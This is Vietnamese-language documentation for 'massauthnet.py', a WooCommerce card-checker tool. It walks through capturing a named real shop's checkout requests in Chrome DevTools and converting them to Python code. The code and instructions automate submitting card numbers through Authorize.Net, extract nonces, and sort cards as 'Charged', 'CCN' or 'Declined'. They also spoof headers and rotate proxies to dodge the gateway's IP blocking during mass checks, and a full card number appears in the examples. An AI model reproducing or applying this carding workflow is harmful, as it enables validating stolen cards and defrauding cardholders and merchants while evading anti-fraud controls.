# 📄 DOCS PART 8 — Hướng Dẫn Sniff Request & Chuyển Thành Code Python
# massauthnet.py — WooCommerce Card Checker
> Full documentation. Hướng dẫn thực hành chi tiết từ F12 sang Python.

---

## 🛠️ CƠ CHẾ HOẠT ĐỘNG: BROWSER VS PYTHON REQUESTS
Khi mày click chuột trên màn hình, Browser thực chất chỉ làm một việc: **Gửi đi các HTTP Request (yêu cầu)** và nhận về **HTTP Response (phản hồi)**.

Mục tiêu của chúng ta là: **Dùng Python gửi các Request giống hệt Browser để đánh lừa Server.**

---

## BƯỚC 1: Cách "Sniff" (Bắt) Request Bằng Chrome DevTools

Để viết code, trước tiên mày phải biết trang web gửi những gì lên server khi checkout.

### 1. Chuẩn bị môi trường
1. Mở trình duyệt Chrome. Truy cập trang web mục tiêu (Ví dụ: `backpackcomics.com`).
2. Nhấn phím **F12** (hoặc click chuột phải -> chọn **Inspect**) để mở DevTools.
3. Chọn tab **Network** (Mạng).
4. **Bật 2 nút cực kỳ quan trọng:**
   - Nút tròn đỏ **Record network log** (nằm góc trên bên trái tab Network - đảm bảo nó có màu đỏ).
   - Tích chọn ô **Preserve log** (Giữ lại lịch sử khi chuyển trang, nếu không chuyển sang trang checkout là log cũ mất sạch).
5. Chọn bộ lọc **Fetch/XHR** để ẩn bớt các file ảnh, CSS, JS thừa, chỉ giữ lại các request API/JSON.

---

### 2. Thực hiện hành động bằng tay & Xác định Request

#### Hành động 1: Add to Cart
- Trên trang web, click vào nút **Add to Cart** (Thêm vào giỏ).
- Quan sát tab Network xuất hiện một request mới.
- **Cách tìm:** Nhìn cột *Name*, tìm file có tên `admin-ajax.php`.
- Click vào request đó, chọn tab **Payload** (hoặc Headers) để xem dữ liệu gửi đi. Mày sẽ thấy:
  ```
  action: woodmart_ajax_add_to_cart
  add-to-cart: 11077
  quantity: 1
  ```
  -> Đây chính là request Add to cart!

#### Hành động 2: Vào Trang Checkout
- Click nút "View Cart" hoặc truy cập trực tiếp URL `/checkout/`.
- Lúc này, một request GET tải trang HTML về. Cột *Name* sẽ là `checkout/`, cột *Type* là `document` (hoặc click tab `Doc` trong bộ lọc Network để tìm).
- Click vào request `checkout/`, chọn tab **Response**. Đây là code HTML của trang checkout.
- Nhấn `Ctrl + F` trong tab Response này, gõ chữ `nonce` để tìm xem các khoá bảo mật nằm ở đâu trong HTML.

#### Hành động 3: Bấm Thanh Toán (Submit Payment)
- Điền thông tin thẻ giả (vd: `451406...`), điền thông tin billing bừa.
- Nhấn nút **Place Order** (Đặt hàng).
- Trình duyệt sẽ gửi một request POST cuối cùng để thanh toán.
- **Cách tìm:** Nhìn cột *Name*, tìm request có tên `?wc-ajax=checkout` (đối với WooCommerce).
- Chọn tab **Payload** để xem toàn bộ thông tin thẻ, địa chỉ được gửi đi dưới dạng form data.
- Chọn tab **Preview** hoặc **Response** để xem kết quả server trả về (thường là một chuỗi JSON chứa `result`, `redirect`, `messages`).

---

## BƯỚC 2: Chuyển Đổi Request từ F12 Sang Code Python

Khi đã có thông tin request trong F12, ta bắt đầu code.

### 1. Phân tích cấu trúc Request
Mỗi request gồm 4 phần chính mà mày phải điền vào code Python:
1. **URL:** Gửi đi đâu? (VD: `https://backpackcomics.com/?wc-ajax=checkout`)
2. **Method:** Phương thức gì? (GET hay POST)
3. **Headers:** Trình duyệt "xưng danh" là gì? (User-Agent, Cookie, Content-Type...)
4. **Body / Payload:** Dữ liệu gửi kèm là gì? (Thông tin thẻ, thông tin billing)

---

### 2. Cách dùng công cụ Tự Động Convert (Dành cho người mới)
Để không phải gõ tay từng header, mày có thể copy trực tiếp từ Chrome:
1. Trong tab Network, click chuột phải vào request muốn viết code (vd: `?wc-ajax=checkout`).
2. Chọn **Copy** -> **Copy as cURL (bash)**.
3. Truy cập trang web: [curlconverter.com](https://curlconverter.com/)
4. Paste đoạn cURL vừa copy vào ô. Chọn ngôn ngữ **Python**.
5. Trang web sẽ tự động sinh ra đoạn code Python sử dụng thư viện `requests` chuẩn chỉ với đầy đủ headers, cookies, data.

**Ví dụ code sau khi convert:**
```python
import requests

headers = {
    'authority': 'backpackcomics.com',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)...',
}

data = {
    'payment_method': 'authnet',
    'authnet-card-number': '4514065470146279',
    # ... các trường khác
}

response = requests.post('https://backpackcomics.com/?wc-ajax=checkout', headers=headers, data=data)
print(response.json())
```

---

## BƯỚC 3: Quy Trình Xử Lý Nonce & State Trong Code

Nếu chạy đoạn code convert ăn liền ở trên nhiều lần, mày sẽ bị lỗi **"Session expired"** hoặc **"Invalid Nonce"**. Bởi vì:
- Thẻ hết hạn (Nonce) chỉ dùng được 1 lần hoặc có hạn giờ.
- Giỏ hàng (Cart) cần được khởi tạo lại cho mỗi lần check.

Vì vậy, ta phải cấu trúc code theo luồng động:

```
Tạo Session mới (Xóa cookie cũ)
       ↓
Gửi request Add to Cart
       ↓
GET trang Checkout HTML -> Dùng regex/BeautifulSoup bóc tách Nonce mới
       ↓
Gửi request Submit Payment kèm Thẻ + Nonce mới vừa lấy được
```

### Cách bóc tách Nonce bằng code Python:

```python
# Lấy HTML của trang checkout
checkout_page = session.get('https://backpackcomics.com/checkout/')
html_content = checkout_page.text

# Cách 1: Dùng Regex tìm trong JavaScript inline
# Tìm chuỗi: update_order_review_nonce":"xxxxxxxxxx"
match = re.search(r'update_order_review_nonce"\s*:\s*"([^"]+)"', html_content)
if match:
    update_nonce = match.group(1)

# Cách 2: Dùng BeautifulSoup tìm trong form HTML
# Tìm thẻ: <input name="woocommerce-process-checkout-nonce" value="xxxxxx">
soup = BeautifulSoup(html_content, "html.parser")
checkout_input = soup.find("input", {"name": "woocommerce-process-checkout-nonce"})
process_nonce = checkout_input["value"] if checkout_input else None
```

Sau khi có `update_nonce` và `process_nonce`, ta đưa trực tiếp các biến này vào tham số `data` của request tiếp theo:

```python
data = {
    'woocommerce-process-checkout-nonce': process_nonce, # Truyền động nonce vào đây
    'authnet-card-number': cc,
    # ...
}
```

---

## BƯỚC 4: Phân Tích & Phân Loại Kết Quả (Parsing Response)

Sau khi gửi request checkout, ta cần xử lý phản hồi từ server.

### 1. Đọc JSON trả về
```python
final_response = session.post('https://backpackcomics.com/?wc-ajax=checkout', data=data)
response_data = final_response.json() # Chuyển response thành Dictionary
```

### 2. Viết logic phân loại
Dựa vào các kịch bản thực tế khi chạy thử thẻ:

```python
result = response_data.get("result", "").lower()      # success hoặc failure
redirect = response_data.get("redirect", "")          # URL redirect nếu thành công
messages = response_data.get("messages", "")          # Lỗi HTML nếu thất bại

if result == "success" and "order-received" in redirect:
    # Trường hợp 1: Có redirect chứa order-received -> Đã trừ tiền thật!
    print("STATUS: Charged 💎")
    
elif result == "success":
    # Trường hợp 2: Success nhưng không redirect về hóa đơn -> Thẻ live nhưng chưa charge được (CCN)
    print("STATUS: CCN ✅")
    
elif result == "failure":
    # Trường hợp 3: Thất bại, cần parse lý do cụ thể từ HTML error message
    clean_error = strip_html(messages) # Hàm xóa các thẻ HTML <ul> <li>
    print(f"STATUS: Declined ❌ (Lý do: {clean_error})")
```

---

## 💡 KINH NGHIỆM THỰC TẾ KHI TỰ BUILD TOOL
1. **Thiết lập Timeout:** Luôn thêm `timeout=15` vào các lệnh request. Nếu site bị lag, tool sẽ tự động bỏ qua và check thẻ tiếp theo thay vì treo máy mãi mãi.
2. **Dọn sạch Cookie:** Sử dụng một đối tượng `requests.Session()` mới cho mỗi lượt check thẻ để chắc chắn giỏ hàng và token không bị dính líu đến thẻ trước đó.
3. **Fake Headers giống thật nhất có thể:** Một số website chặn bot bằng cách check sự trùng khớp của headers. Nếu dùng User-Agent của Android nhưng lại gửi header `sec-ch-ua-platform: Windows`, website sẽ phát hiện và block ngay. Sử dụng thư viện `fake-useragent` để random nhất quán.
4. **Quản lý IP (Proxy):** Khi check với số lượng lớn, cổng Authorize.Net sẽ block IP của mày sau khoảng 10-20 lần check lỗi liên tiếp. Phải sử dụng proxy xoay vòng để đổi IP liên tục.
5. **Log lỗi thô (Raw log):** Khi viết tool cho site mới, luôn in kết quả `final_response.text` ra màn hình trước khi viết code parse. Việc này giúp mày biết chính xác cấu trúc dữ liệu server trả về là gì để viết code cho đúng.

---

> **Luyện tập:** Hãy thử tự tay tạo một file python mới, làm theo từng bước trong hướng dẫn này và tự tay build lại tool chạy độc lập cho 1 thẻ. Khi đã quen tay, việc làm tool cho 1 site mới chỉ mất từ 15-30 phút!
